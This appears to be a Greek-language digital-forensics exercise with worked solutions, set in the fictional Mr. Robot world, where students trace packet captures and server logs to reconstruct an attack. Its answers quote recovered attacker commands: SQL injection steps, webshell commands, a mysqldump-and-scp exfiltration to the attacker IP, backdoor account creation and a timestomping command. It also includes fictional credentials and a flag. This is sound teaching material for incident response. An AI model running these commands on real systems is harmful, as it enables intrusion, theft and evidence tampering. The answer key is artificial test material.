> **Ενημέρωση.** Με ένταλμα, το FBI είχε τοποθετήσει θύρα **SPAN** στην πλευρά LAN του router του arcade. Ο router είναι ένα Raspberry Pi και η καταγραφή γίνεται από την τοπική πλευρά, πριν το NAT. Καλύπτει το βράδυ της **9ης Μαΐου 2015, 20:30–22:36 EDT**. Πρέπει να συνδέσετε την κίνηση με το laptop του EV01 και με την καταστροφή στο Steel Mountain.
>
> Όπως σε κάθε πραγματική καταγραφή, **η περισσότερη κίνηση είναι κανονική**: YouTube, Reddit, ειδήσεις, Windows Update, iCloud, ένα κινητό, ένα VPN. Οι ύποπτες συνεδρίες είναι μερικές εκατοντάδες πακέτα μέσα σε πάνω από 10.000. Ξεκινήστε βρίσκοντας **ποιος είναι ποιος** στο LAN, ώστε να βάλετε τον «θόρυβο» στην άκρη.
>
> **Ρύθμιση:** *View → Time Display Format → UTC Date and Time of Day*. Όλες οι ώρες παρακάτω είναι σε UTC, με EDT (UTC−4) όπου βοηθά.

#### Ερ. 2.1 Διάρκεια, πλήθος πακέτων, τοπικοί hosts και ο ρόλος τους.

**Υπόδειξη:** αναγνωρίστε τους hosts από το OUI της MAC, το TTL, το hostname σε DHCP/mDNS και το User-Agent. Χρησιμοποιήστε *Statistics → Endpoints → Ethernet* με ενεργό το name resolution, και τα φίλτρα `dhcp`, `mdns`, `http.user_agent`.

<details>
<summary>Λύση</summary>

![capinfos](screenshots/P12_capinfos_overview.png)
![hosts](screenshots/P17_lan_host_profiles.png)

**10.479 πακέτα**, από 2015-05-10 **00:30:58 UTC** έως **02:36:10 UTC** (20:30–22:36 EDT). Το capinfos δείχνει τις ώρες στη ζώνη του αναλυτή (στο στιγμιότυπο UTC+3), οπότε προσοχή στη μετατροπή.

| IP | Συσκευή | Πώς το ξέρουμε | Κίνηση |
|---|---|---|---|
| 10.0.42.1 | Router «funsociety» (Raspberry Pi) | OUI B8:27:EB, DHCP server/DNS | Ερ. 2.3 |
| **10.0.42.17** | **FSOC-ARCADE-02** (Dell, Windows 8.1) | DHCP option 12, TTL 128, UA Firefox/37 και `python-requests … Windows/8.1` | Κανονική (Windows Update, Thunderbird IMAPS, HN, Wikipedia, GitHub) **και όλη η ύποπτη** |
| 10.0.42.23 | `D0L0RES-MBP.local` (Apple, macOS) | mDNS, TTL 64 | iCloud/NTP και μετά **OpenVPN UDP/1194** προς `gw-ny2.cloakvpn.net` (192.0.2.55) από 20:38 έως 22:12 |
| 10.0.42.31 | **MOBLEY-PC** (Gigabyte, Windows 7) | DHCP renew 21:01, TTL 128, UA Chrome/42 Windows NT 6.1 | YouTube (googlevideo), Reddit, nytimes.com σε HTTP, SSDP, NBNS WPAD |
| 10.0.42.40 | `android-3f0b5a1e0509c0de` (LG **Nexus 5**, Android 5.1) | DHCP 20:36, OUI LG, UA `Dalvik/2.1.0 … Nexus 5` | connectivity check, NTP, Google push (5228) |

![conversations](screenshots/P13_tshark_tcp_conversations.png)

Στο *Statistics → Conversations* οι **μεγαλύτερες** σε όγκο συνομιλίες είναι κανονικές: το YouTube του Mobley (~3,5 MB), το Reddit, η Wikipedia. Αν ταξινομήσουμε με βάση το **Duration**, ξεχωρίζουν τρεις: το IRC στη θύρα 6667 (~92′), το IMAPS στη 993 (~2 ώρες, Thunderbird IDLE) και ο πρώτος Tor relay στη 9001 (~40′). Ο όγκος δεν αποκαλύπτει την κακόβουλη κίνηση. Την αποκαλύπτουν **τα ασυνήθιστα πρωτόκολλα και θύρες, τα ονόματα και η διάρκεια**.

Το Nexus 5 είναι το ίδιο μοντέλο κινητού με αυτό στα EXIF των φωτογραφιών του EV01, άρα πιθανότατα είναι το κινητό του Elliot.
</details>

#### Ερ. 2.2 Ποιο μηχάνημα είναι το 10.0.42.17; Αποδείξτε ότι είναι το laptop του EV01.

<details>
<summary>Λύση</summary>

![DHCP](screenshots/P01_ws_dhcp_hostname_mac.png)

Φίλτρο `dhcp`, DHCP Request (πακέτο 4). Option 12/81 client name **`FSOC-ARCADE-02`**, vendor class `MSFT 5.0`, client MAC **b8:ac:6f:50:95:09**, που το Wireshark αναγνωρίζει ως **Dell**. Το ACK δίνει την 10.0.42.17 με domain `funsociety.lan`.

Η σύνδεση με το EV01: ίδιο hostname, ίδια IP και domain (κλειδί Tcpip στο registry), και η MAC ταιριάζει με το TrackerDataBlock των `.lnk` του EV01.
</details>

#### Ερ. 2.3 Τι συσκευή είναι ο router 10.0.42.1; Πώς το ξέρετε;

<details>
<summary>Λύση</summary>

![ARP](screenshots/P02_ws_gateway_oui_raspberrypi.png)

Η απάντηση ARP δείχνει MAC `b8:27:eb:05:09:ff`. Το OUI `B8:27:EB` ανήκει στο **Raspberry Pi Foundation** (`RaspberryPiF_05:09:ff`). Ταιριάζει με το `DefaultGatewayMac` του δικτύου «funsociety» στο registry του EV01 (NetworkList\Signatures).
</details>

#### Ερ. 2.4 Ποια είναι η δημόσια IP του arcade; Πού αλλού εμφανίζεται και γιατί έχει σημασία;

<details>
<summary>Λύση</summary>

![checkip](screenshots/P03_ws_follow_checkip_public_ip.png)

Στις 00:31:20 UTC το `curl/7.42.1` ρωτά το `checkip.dyndns.org`, που απαντά **`Current IP Address: 203.0.113.22`**. Η ίδια IP:
- είναι το «real egress» στο **διαγραμμένο** `cs30_incident_notes_ORIG.txt` του EV01,
- εμφανίζεται στο banner του IRC (`samsepi0l!sam@203.0.113.22`),
- υπάρχει στα logs της E Corp (Μέρος 3).

Με το CS30 μιλούσε η fsociety, όχι ο Colby.
</details>

#### Ερ. 2.5 Ποιες κρυπτογραφημένες συνδέσεις μοιάζουν με Tor, και με ποια κριτήρια;

<details>
<summary>Λύση</summary>

![TLS](screenshots/P04_ws_tor_tls_handshakes.png)
![SNI και issuer](screenshots/P18_tls_sni_vs_issuer.png)

Φίλτρο `tls.handshake.type == 11` (Certificate). Υπάρχουν πάνω από 30 συνεδρίες HTTPS, όλες TLS 1.2, οπότε το περιεχόμενο δεν βοηθά. Συγκρίνουμε το **SNI** με τον **issuer** του πιστοποιητικού:
- Οι κανονικές συνεδρίες έχουν πραγματικό όνομα και γνωστή CA: Google Internet Authority G2, DigiCert, COMODO, GlobalSign, Microsoft IT SSL, Apple Server Authentication CA.
- Ξεχωρίζουν τρεις μακροχρόνιες συνδέσεις του 10.0.42.17 προς **192.0.2.101:9001**, **198.51.100.201:443** και **192.0.2.140:9001**, που ξεκινούν στις 00:33 UTC.

Ενδείξεις Tor:
1. Θύρα **9001**, η συνηθισμένη ORPort.
2. Το SNI είναι ένα τυχαίο `www.<random>.com` χωρίς αντίστοιχο ερώτημα DNS.
3. Τα πιστοποιητικά είναι self-signed, με τυχαίο subject `www.<random>.net` και issuer `www.<random>.com`. Αυτό είναι το τυπικό μοτίβο των Tor relays.
4. Τα records έχουν σταθερά μεγέθη (cells των ~514 bytes).

Αυτό συμφωνεί με το Tor Browser που βρήκαμε στο EV01. Το OpenVPN της Darlene είναι κι αυτό κρυπτογραφημένο, αλλά **δεν** είναι Tor: είναι UDP/1194 προς σταθερό server με όνομα DNS. Το VPN δεν είναι παράνομο, εξηγεί όμως γιατί η δική της πλευρά της συζήτησης στο IRC δεν φαίνεται στην καταγραφή.
</details>

#### Ερ. 2.6 Τι συζητήθηκε στο IRC (nicks, κρίσιμα μηνύματα και ώρες);

<details>
<summary>Λύση</summary>

![IRC](screenshots/P05_ws_follow_irc_fsociety.png)

Φίλτρο `irc` → *Follow TCP Stream*. Server `irc.fsoc-relay.net` (203.0.113.66:6667), **χωρίς κρυπτογράφηση**. NICK **samsepi0l**, κανάλι **#fsociety**, παρόντες οι @D0loresH4ze, mr_robot, trenton, mobley, romero. Κρίσιμα μηνύματα (EDT):
- 20:42 «vault-b at 18C»
- 20:44 mr_robot: «DA confirms stage two at the same hour»
- 21:06 «sent D the mail»
- 21:58:45 **«task sent. override at 22:00»**
- 22:00 «broadcast is out»
- 22:08 «vault-b climbing. alarm suppressed»
- 22:11 «everyone off. wipe»
</details>

#### Ερ. 2.7 🌐 Ποιος είναι ο κωδικός του zip της Dark Army και πώς προκύπτει;

<details>
<summary>Λύση</summary>

![Eldorado](screenshots/W05_untappedcities_eldorado_arcade.png)

Το topic του καναλιού (numeric 332) γράφει: *«s2 ack zip pw = name on the sign of the real arcade at Surf Ave & Bowery, lowercase»*. Με αναζήτηση για το arcade της fsociety στο Coney Island (ή από τον χάρτη της Ερ. 1.7) βρίσκουμε το **Eldorado Arcade** (Surf Avenue & The Bowery). Ο κωδικός είναι **`eldorado`**.
</details>

#### Ερ. 2.8 Ποιος στόχος σαρώθηκε, με ποια τεχνική, και ποιες θύρες είναι ανοιχτές, κλειστές ή φιλτραρισμένες;

<details>
<summary>Λύση</summary>

![scan](screenshots/P06_ws_syn_scan_ecorp_vpn.png)

Στις 00:52:01 UTC (20:52 EDT) γίνεται ερώτημα DNS για το `vpn.e-corp-usa.com` (192.0.2.80) και αμέσως μετά 20 SYN μέσα σε ~22 ms από την ίδια θύρα πηγής (61337), με window 1024 και τις θύρες σε τυχαία σειρά. Πρόκειται για **TCP SYN (half-open) scan**, όπως το `nmap -sS`.
- **Ανοιχτές:** 443, 1723 (PPTP) και 8443. Απαντούν με SYN/ACK και ο σαρωτής κλείνει με RST.
- **Κλειστές:** 22 και 80 (RST/ACK).
- **Φιλτραρισμένες:** οι υπόλοιπες, χωρίς απάντηση.

Φίλτρα: `ip.addr==192.0.2.80`, `tcp.flags.syn==1 && tcp.flags.ack==1`.
</details>

#### Ερ. 2.9 Βρείτε τα διαπιστευτήρια email και το περιεχόμενο του μηνύματος που στάλθηκε.

<details>
<summary>Λύση</summary>

![SMTP](screenshots/P07_ws_follow_smtp_auth_login.png)

Στις 01:05:50 UTC γίνεται αποστολή SMTP (θύρα 587) προς το `mail.cypherbox.net` **χωρίς STARTTLS**, με `AUTH LOGIN`. Με CyberChef → *From Base64*: το `ZS5hbGRlcnNvbkBjeXBoZXJib3gubmV0` δίνει **`e.alderson@cypherbox.net`** και το `cXdlcnR5LXRoZS1maXNoLTA1MDk=` δίνει **`qwerty-the-fish-0509`**.

Το μήνυμα πηγαίνει στο `d0lores.h4ze@cypherbox.net` με θέμα «backup» και λέει «the plan is in keys.7z on the arcade box. encrypted. you know the wheel and the year». Είναι το ίδιο hint με την Ερ. 1.20. Ο κωδικός θυμίζει και το ψάρι «qwerty».
</details>

#### Ερ. 2.10 Υπάρχει κρυφό κανάλι στο DNS; Αποκωδικοποιήστε και τις δύο κατευθύνσεις.

<details>
<summary>Λύση</summary>

![DNS TXT](screenshots/P08_ws_dns_txt_tunnel.png)
![Αποκωδικοποίηση](screenshots/P15_dns_tunnel_decode.png)

Φίλτρο `dns.qry.type == 16`. Από τις 01:20 UTC γίνονται ερωτήματα TXT προς `NN.<label>.t.wr-relay.net`. Πρόκειται για DNS tunneling (C2 / κρυφό κανάλι):
- **Προς τα έξω**, τα labels είναι σε Base32: `SAMSEPI0L READY STAGE1 ARMED`.
- **Προς τα μέσα**, οι απαντήσεις TXT ενωμένες είναι σε Base64: **`WR: KEYS STAY WITH US. COLBY STORY HOLDS. 2200 EDT. DO NOT CONTACT AGAIN.`**

Το «wr» στο domain παραπέμπει στη Whiterose.
</details>

#### Ερ. 2.11 Εξαγάγετε το αρχείο που κατέβηκε από την Dark Army. Τι περιέχει; Δώστε το FLAG.

<details>
<summary>Λύση</summary>

![follow zip](screenshots/P11_ws_follow_darkarmy_zip.png)
![Εξαγωγή και αποκρυπτογράφηση](screenshots/P14_export_objects_zip_decrypt.png)

Στις 01:30:40 UTC: `GET http://cdn.d4rkarmy.biz/s2/stage2_ack.zip` (192.0.2.77, nginx). Το εξάγουμε με *File → Export Objects → HTTP* → `stage2_ack.zip`, 417 bytes, ZipCrypto. Με τον κωδικό **`eldorado`** (Ερ. 2.7) παίρνουμε: «STAGE TWO ACKNOWLEDGED. Targets: E Corp primary data centers (NY-1, NY-2, Dallas). Window 22:00 EDT. Key material retained by us. Condition: CS30 attribution remains on T. Colby. – WR».

**FLAG: `FSOC{d4rk_4rmy_h0ld5_th3_k3y5}`**
</details>

#### Ερ. 2.12 Με ποιο σύστημα επικοινωνεί το laptop στη θύρα 8080, με ποιο εργαλείο και με ποια διαπιστευτήρια;

<details>
<summary>Λύση</summary>

![Basic auth](screenshots/P10_ws_http_basic_auth_pi.png)

Φίλτρο `http.authbasic`. Ο host είναι το **`relay.smny1-hvac.net`** (203.0.113.50:8080), ένα API σε Werkzeug/Python. Το User-Agent `python-requests/2.7.0 … Windows/8.1` δείχνει ότι τρέχει script από το laptop. Το node είναι το **`SMNY1-PI`**: το Raspberry Pi στο Steel Mountain NY1. Το HTTP Basic auth περιέχει **`samsepi0l:STLMTN-vault-b!`** (σε Base64 στο header· το Wireshark το αποκωδικοποιεί στο πεδίο *Credentials*). Το script ρωτά την κατάσταση κάθε 5′ από τις 01:40 UTC.
</details>

#### Ερ. 2.13 Ποια εντολή στάλθηκε σε αυτό το σύστημα, πότε, και για πότε προγραμματίστηκε;

<details>
<summary>Λύση</summary>

![POST task](screenshots/P09_ws_follow_pi_task_override.png)

Φίλτρο `http.request.method == "POST"`. Στις **01:58:40 UTC (21:58:40 EDT)** το laptop στέλνει `POST /api/v1/task` με το εξής JSON: `{"node":"SMNY1-PI","zone":"vault-b","action":"override","target":"max","suppress_bms_alarm":true,"at":"2015-05-09T22:00:00-04:00","operator":"samsepi0l"}`. Η απάντηση είναι `202 ACCEPTED`, task `t-0509-2200`, status **scheduled**. Ταιριάζει με το «task sent» στο IRC (21:58:45).
</details>

#### Ερ. 2.14 Τι συνέβη στο vault-b μετά τις 22:00 EDT; Πότε χάθηκε η επαφή με τη συσκευή;

<details>
<summary>Λύση</summary>

![Χρονολόγιο](screenshots/P16_pi_status_timeline.png)

Οι απαντήσεις του `/api/v1/status` δείχνουν:
- Έως τις 21:55 EDT: θερμοκρασία περίπου 18 °C, mode `monitor`, alarm `normal`.
- Από τις 22:00: mode **`override`**, **`bms_alarm: suppressed`**, θερμοκρασία 18,5 → 26,3 → 34,0 → 41,9 → 49,8 → 57,4 → 65,1 → **72,7 °C** (22:35). Δηλαδή περίπου +1,5 °C το λεπτό, ενώ οι ταινίες χρειάζονται περίπου 18 °C (βλ. το φυλλάδιο στο EV01).
- 22:36:10: **`504 node unreachable (last seen 22:33:51)`**. Το Pi χάθηκε, πιθανότατα από τη ζημιά ή επειδή κάποιος επενέβη.

Συμπέρασμα: τα offline backups καταστράφηκαν **σκόπιμα**, με τους συναγερμούς απενεργοποιημένους.
</details>

#### Ερ. 2.15 Φτιάξτε χρονολόγιο της βραδιάς και συνδέστε κάθε γεγονός με artifact του EV01 ή του EV03.

<details>
<summary>Λύση</summary>

| EDT | Γεγονός (PCAP) | Συσχέτιση |
|---|---|---|
| 20:31 | DHCP FSOC-ARCADE-02, checkip → 203.0.113.22 | registry/LNK του EV01 · διαγραμμένη σημείωση CS30 · logs EV03 |
| 20:33 | Tor (3 relays) | Tor Browser, BAM/UserAssist (EV01) |
| 20:40 | IRC #fsociety (samsepi0l) | HexChat logs (EV01) |
| 20:52 | SYN scan στο vpn.e-corp-usa.com | |
| 21:05 | SMTP προς D0loresH4ze: «keys.7z… wheel and year» | keys.7z, κρυφή σημείωση (EV01) |
| 21:20 | DNS tunnel ↔ WR | da_cisco.log (EV01) |
| 21:30 | stage2_ack.zip (Dark Army) | five_nine.txt (EV01) |
| 21:58:40 | POST override vault-b @22:00 | whiteboard «Pi → HVAC», κάρτα STLMTN (EV01) |
| 22:00–22:35 | vault-b 18 → 73 °C, συναγερμός απενεργοποιημένος | |
| 22:06–22:12 | Σιωπά το Nexus 5 (τελευταίο πακέτο 22:06), μετά το MOBLEY-PC (22:11) και το VPN της Darlene (22:12). Το laptop στέλνει IRC QUIT στις 22:12:05 | «everyone off. wipe» στο IRC |
| 22:12–22:36 | Από το laptop φεύγει μόνο **αυτόματη** κίνηση: polling `python-requests` ανά 5′, Thunderbird IDLE, Windows Update (22:21) | Το script έτρεχε χωρίς κανέναν στο πληκτρολόγιο |
| 22:36 | Το Pi δεν απαντά | |
| 22:58 | | Φωτογραφία Times Square (EV01) |

Η φωτογραφία της Times Square στις 22:58 ταιριάζει με το ότι ο Elliot έφυγε από το arcade με το κινητό του γύρω στις 22:06–22:12. Το laptop έμεινε πίσω και συνέχισε να δουλεύει μόνο του.

**Τι δεν αποδεικνύει η καταγραφή:** τι περιείχε η κίνηση Tor και VPN, και ποιος καθόταν στο πληκτρολόγιο. Ούτε το «broadcast» φαίνεται· πιθανότατα έγινε μέσω Tor.
</details>

---

## Μέρος 3: Logs της E Corp (EV03)

> **Ενημέρωση.** Η E Corp έδωσε στο FBI logs από τρία συστήματα, για τη νύχτα του DDoS (14→15 Απριλίου 2015) και για την πρώτη παραβίαση του CS30 (2 Απριλίου). Απαντήστε σε τρία ερωτήματα: πώς μπήκαν οι επιτιθέμενοι, τι έκαναν με «κάλυψη» το DDoS, και αν στέκει η αναφορά της Allsafe που ρίχνει την ευθύνη στον Terry Colby (198.51.100.84).
>
> **Ώρες:** τα EVTX είναι σε UTC (`SystemTime`)· το Event Viewer τα δείχνει στη ζώνη του δικού σας PC. Τα logs του Linux και το `cs30_conn.log` είναι σε **EDT (UTC−4)**· το Apache γράφει τη διαφορά ώρας (`-0400`).

```
EV03_logs/
├── CS30/            Security.evtx, System.evtx (Windows Server 2012 R2, CS30.ecorp.local) · cs30_conn.log (netmon agent)
├── ecorp-web01/     var/log/apache2/{access,error}.log · var/log/mysql/{mysql,error}.log · var/log/{auth.log,syslog} · home/deploy/.bash_history
└── ecorp-fw01/      kern.log (iptables περιμέτρου)
```

![Event Viewer](screenshots/L01_eventviewer_security_overview.png)

### Ενότητα Α: Windows server CS30 (EVTX)

#### Ερ. 3.1 Ποιο είναι το πρώτο συμβάν στο Security.evtx του CS30 και τι σημαίνει;

<details>
<summary>Λύση</summary>

![1102](screenshots/L02_winevent_1102_log_cleared.png)

Το πρώτο συμβάν είναι το **Event 1102 «The audit log was cleared»** στις **2015-04-02 11:52:14 UTC** (07:52 EDT), από τον λογαριασμό **ECORP\svc_backup** (Logon ID 0x2C41E7). Ό,τι είχε προηγηθεί, μαζί και η πρώτη είσοδος του επιτιθέμενου, έχει χαθεί. Ένα Security log που ξεκινά με 1102 είναι από μόνο του ένδειξη παραβίασης.
</details>

#### Ερ. 3.2 Τι ξέχασε να καθαρίσει ο επιτιθέμενος; Ποιες υπηρεσίες εγκαταστάθηκαν και πότε;

<details>
<summary>Λύση</summary>

![7045](screenshots/L03_winevent_7045_services.png)

**Το System.evtx δεν καθαρίστηκε.** Τρία λεπτά πριν το 1102 υπάρχουν δύο συμβάντα **7045 (service installed)**:
- 11:49:31 UTC: **`ecorpdiag`**, kernel mode driver, `\SystemRoot\System32\drivers\ecorpdiag.sys`, system start. Αυτό είναι το rootkit.
- 11:49:40 UTC: **`WinHelperSvc`**, `C:\ecorp\fsociety\svchost32.exe -k netsvcs`, auto start, LocalSystem.

Ακολουθούν συμβάντα 7036 (running). Στις 15/4, 04:05 UTC, μέσα στο DDoS, εμφανίζεται ένα 7031 (η υπηρεσία κατέρρευσε και ξεκίνησε ξανά). Στις 06:17 UTC υπάρχει συμβάν «stopped», και το **1074** δείχνει επανεκκίνηση από τον **ALLSAFE\ealderson** με σχόλιο «Allsafe IR - rootkit removed».
</details>

#### Ερ. 3.3 Ποιος λογαριασμός-backdoor δημιουργήθηκε, από ποιον, και σε ποια ομάδα προστέθηκε;

<details>
<summary>Λύση</summary>

![4720/4732](screenshots/L04_winevent_4720_4732_backdoor_account.png)

Στις 11:54:03 UTC, συμβάν **4720**: ο `svc_backup` δημιούργησε τον τοπικό χρήστη **`ecorp_sync`** (SID …-1131). Το 4688 δείχνει την εντολή `net user ecorp_sync Sync!2015apr /add`, με τον κωδικό σε καθαρό κείμενο στη γραμμή εντολών. Στις 11:54:12, συμβάν **4732**: ο λογαριασμός προστέθηκε στους **Administrators**. Μετά το 4688 δείχνει `attrib +h +s C:\ecorp\fsociety & echo LEAVE ME HERE> …\readme.txt`, δηλαδή το «readme» της fsociety.
</details>

#### Ερ. 3.4 Ποιος συνδέθηκε στο CS30 κατά το περιστατικό της 15/4, με ποιο LogonType και από ποια IP;

<details>
<summary>Λύση</summary>

![4624](screenshots/L05_winevent_4624_rdp_ealderson.png)

Στις **2015-04-15 05:42:18 UTC** (01:42 EDT): **4624, LogonType 10 (RemoteInteractive/RDP)** για τον **ALLSAFE\ealderson** από την **10.20.1.45** (workstation `ASC-SOC-JMP01`), Logon ID 0x3A90F21. Αμέσως μετά ακολουθεί **4672** (ειδικά δικαιώματα: SeDebug, SeBackup, SeLoadDriver…). Η αποσύνδεση (4634) γίνεται στις 06:30:58 UTC. Ταιριάζει με την εγγραφή RunMRU `mstsc /v:10.31.7.30` και με το Wi-Fi ALLSAFE-GUEST του EV01.
</details>

#### Ερ. 3.5 Τι έκανε αυτός ο χρήστης στη συνεδρία; Υπάρχουν ενδείξεις παραποίησης αποδεικτικών στοιχείων;

<details>
<summary>Λύση</summary>

![4688/4663](screenshots/L06_winevent_4688_4663_tampering.png)

Από τα συμβάντα 4688 (με Process Command Line) και 4663 (WriteData), σε UTC:
- 05:44–05:51: `taskmgr`, `cmd`, `netstat -anob`, `sc query type= driver`. Κανονικός αρχικός έλεγχος.
- 06:03–06:17: `dir /a C:\ecorp\fsociety`, `notepad readme.txt`, `sc stop/delete ecorpdiag`. Αφαίρεση του rootkit.
- 06:20:23 `notepad C:\ecorp\logs\cs30_conn.log`, και στις 06:23:51 **4663 WriteData** στο ίδιο αρχείο. **Ένας αναλυτής απόκρισης σε περιστατικά δεν γράφει ποτέ σε log που αποτελεί αποδεικτικό στοιχείο.**
- 06:27–06:28 `notepad readme.txt` και 4663 WriteData. Το readme άλλαξε.
- 06:29:38 **`powershell -nop -c "(Get-Item C:\ecorp\logs\cs30_conn.log).LastWriteTime='04/14/2015 22:10:00'"`**. Αυτό είναι **timestomping**, για να κρυφτεί η αλλαγή.
- 06:30:20 `shutdown /r`.

Η ακολουθία συμφωνεί, βήμα προς βήμα, με τη διαγραμμένη σημείωση `cs30_incident_notes_ORIG.txt` του EV01.
</details>

#### Ερ. 3.6 Το `cs30_conn.log` δείχνει την IP του Terry Colby. Το επιβεβαιώνει το firewall;

<details>
<summary>Λύση</summary>

![conn και firewall](screenshots/L07_cs30_conn_vs_firewall.png)

Στο `cs30_conn.log` υπάρχουν δύο γραμμές του `svchost32.exe` προς **198.51.100.84:443**, στις 00:06:20 και 01:58:03 EDT. Στις **ίδιες ακριβώς ώρες** και θύρες πηγής (49711, 49822), το `ecorp-fw01/kern.log` καταγράφει `SRC=10.31.7.30 DST=`**`203.0.113.22`**` DPT=443`.

Το firewall είναι ανεξάρτητη πηγή, που ο Elliot δεν άγγιξε. Το log του CS30 **παραποιήθηκε** (το 4663 και το timestomp της Ερ. 3.5). Η 203.0.113.22 είναι η δημόσια IP του arcade της fsociety (checkip στο EV02).
</details>

### Ενότητα Β: Web server ecorp-web01 (Apache, MySQL, Linux)

#### Ερ. 3.7 Περιγράψτε το DDoS στον web server: διάρκεια, κορύφωση, πλήθος πηγών, αποτέλεσμα.

<details>
<summary>Λύση</summary>

![DDoS](screenshots/L08_apache_ddos_stats.png)

Η επίθεση διαρκεί από τις **23:55 έως περίπου τις 00:40 EDT** (14→15/4) και κορυφώνεται στις **00:07** με 221 αιτήματα το λεπτό (η κανονική κίνηση είναι λίγα αιτήματα το λεπτό). Περίπου **418 μοναδικές IP** στέλνουν σε αυτό το διάστημα `GET /?<random>=<random>` (cache-busting), με User-Agent `MSIE 6.0`, Firefox 31 ή `-`. Αποτέλεσμα: **3.210 απαντήσεις 503**. Στο `error.log` εμφανίζεται «AH00161: server reached MaxRequestWorkers» από τις 23:59:38. Στο firewall υπάρχουν 400 εγγραφές `FW-IN-SYN-LIMIT`, και στο syslog «Possible SYN flooding on port 80» και «nf_conntrack: table full» (Ερ. 3.13).
</details>

#### Ερ. 3.8 Κρυμμένος μέσα στον «θόρυβο» του DDoS, ποιος έκανε SQL injection, με ποιο εργαλείο, σε ποια σελίδα και παράμετρο, και με ποια τεχνική;

<details>
<summary>Λύση</summary>

![sqlmap](screenshots/L09_apache_sqlmap_sqli.png)

IP **203.0.113.22**, User-Agent **`sqlmap/1.0-dev-nongit-20150414`**. Η επίθεση ξεκινά στις 00:11:02 EDT στο **`/investors/search.php?q=`**:
1. Δοκιμή με `'` → **HTTP 500**, και στο `error.log` «You have an error in your SQL syntax … line 39».
2. Έλεγχοι Boolean (`AND 1=1` / `1=2`).
3. `ORDER BY` για να βρεθεί το πλήθος των στηλών (5).
4. Εξαγωγή με **UNION**: `version()`, `INFORMATION_SCHEMA.SCHEMATA`, οι πίνακες (`TABLES`) της βάσης `ecorp_ir` (hex `0x65636f72705f6972`), `admin_users(username,password)` και `count(*)` του `customer_accounts`.
</details>

#### Ερ. 3.9 Τι δείχνει το general log της MySQL; Ποια δεδομένα διέρρευσαν;

<details>
<summary>Λύση</summary>

![mysql](screenshots/L10_mysql_general_log.png)

Το general log (`mysql.log`) δείχνει τα ερωτήματα όπως εκτελέστηκαν, μαζί με το `UNION ALL SELECT … CONCAT(0x716a7a7071, …)` (τους δείκτες του sqlmap).
- 00:19:58: είσοδος στο admin ως **`ir_admin`** / `MD5('Spring2015!')`. Ο κωδικός «έσπασε» από το hash του `admin_users`.
- 00:22:12: το `INSERT INTO media … 'ir_banner.php'` καταγράφει το ανέβασμα του αρχείου.
- 00:24:15: το thread 4471 εκτελεί `Connect ecorp_web@localhost on ecorp_ir`, `SHOW CREATE TABLE customer_accounts`, `SELECT /*!40001 SQL_NO_CACHE */ * FROM customer_accounts`. Αυτή είναι η υπογραφή του **mysqldump**.

**Διέρρευσε ολόκληρος ο πίνακας πελατών.** Στο `mysql/error.log` υπάρχουν «Too many connections» και διακοπτόμενες συνδέσεις λόγω του DDoS.
</details>

#### Ερ. 3.10 Πώς απέκτησε ο επιτιθέμενος δυνατότητα εκτέλεσης εντολών στον server; Ποιες εντολές έτρεξε;

<details>
<summary>Λύση</summary>

![webshell](screenshots/L11_apache_webshell_commands.png)

Η ακολουθία (EDT):
- 00:19:58: `POST /admin/login.php` → **302** (επιτυχής είσοδος).
- 00:22:12: `POST /admin/upload.php` (media). Στις 00:22:30 εκτελείται για πρώτη φορά το **webshell `/uploads/2015/04/ir_banner.php?c=`**.
- Εντολές: `id`, `uname -a`, `cat /var/www/ecorp/config/db.php` (κωδικός της βάσης), **`mysqldump -uecorp_web -p'Ir2015!web' ecorp_ir customer_accounts | gzip > /tmp/.ca.gz`**, `cat /home/deploy/.ssh/notes.txt` (από εδώ πήρε τον κωδικό SSH του `deploy`), `ls -la /tmp`.

Το webshell καλείται με User-Agent `curl/7.42.1`, το ίδιο με το checkip του EV02.
</details>

#### Ερ. 3.11 Πώς έγινε η είσοδος μέσω SSH; Πέτυχε το brute force; Ποιος backdoor χρήστης δημιουργήθηκε;

<details>
<summary>Λύση</summary>

![auth](screenshots/L12_authlog_ssh_backdoor.png)

Υπάρχουν **160 γραμμές `Failed password`** από IP του botnet (root, admin, oracle, test…). Καμία δεν πέτυχε· είναι θόρυβος. Η πραγματική είσοδος είναι **`Accepted password for deploy from 203.0.113.22`** στις **00:29:51 EDT**, με τον κωδικό από το `notes.txt` (Ερ. 3.10), όχι από το brute force. Ακολουθούν:
- **sudo** `useradd -m -s /bin/bash -G sudo sysbackup` (00:31:02)
- `passwd sysbackup`
- `tee -a /home/sysbackup/.ssh/authorized_keys` (κλειδί SSH)
- `crontab -u root /tmp/.c`
- `rm -f /tmp/.c /tmp/.ca.gz`

Στις 00:52:03: **`Accepted publickey for sysbackup from 203.0.113.22`**. Το backdoor λειτουργεί.
</details>

#### Ερ. 3.12 Ποιον μηχανισμό persistence δείχνουν το syslog και το bash_history; Πώς βγήκαν τα δεδομένα έξω;

<details>
<summary>Λύση</summary>

![syslog](screenshots/L13_syslog_synflood_cron.png)

Στο syslog, 00:33:31: `crontab[14622]: (root) REPLACE (root)` και RELOAD. Από τις 00:40 και κάθε 15′ τρέχει `(root) CMD (/usr/local/bin/.ecorp-sync.sh …)`, ένα κρυφό script που λειτουργεί ως **persistence μέσω cron**.

Στο `.bash_history` του χρήστη `deploy` φαίνεται όλη η ακολουθία, μαζί με το **`scp /tmp/.ca.gz sam@203.0.113.22:/srv/drop/`**. Αυτή είναι η **εξαγωγή** (exfiltration) του dump, προς τον χρήστη «sam» στην IP της fsociety. Δεν υπάρχει `history -c`, οπότε το ιστορικό σώθηκε.
</details>

#### Ερ. 3.13 Πώς φαίνεται το DDoS στα μηνύματα του kernel;

<details>
<summary>Λύση</summary>

Δείτε το πάνω μέρος του στιγμιότυπου L13. Από τις 23:56 EDT το syslog γράφει «**TCP: Possible SYN flooding on port 80. Sending cookies.**» περίπου κάθε 5′, και στις 00:02:30 «**nf_conntrack: table full, dropping packet**». Ο kernel ενεργοποίησε τα SYN cookies. Αυτό ταιριάζει με τις 400 εγγραφές `FW-IN-SYN-LIMIT` του firewall και τα 503 του Apache.
</details>

### Ενότητα Γ: Συσχέτιση

#### Ερ. 3.14 Σε ποιες πηγές εμφανίζονται οι 203.0.113.22 και 198.51.100.84; Τι συμπεραίνετε;

<details>
<summary>Λύση</summary>

![Συσχέτιση](screenshots/L14_ip_correlation.png)

- Η **203.0.113.22** εμφανίζεται στο firewall, στα access/error logs του Apache, στο auth.log και στο bash_history. Στα άλλα τεκμήρια: στη διαγραμμένη σημείωση και στο email της Darlene στο EV01 (X-Originating-IP), στο checkip και στο IRC του EV02.
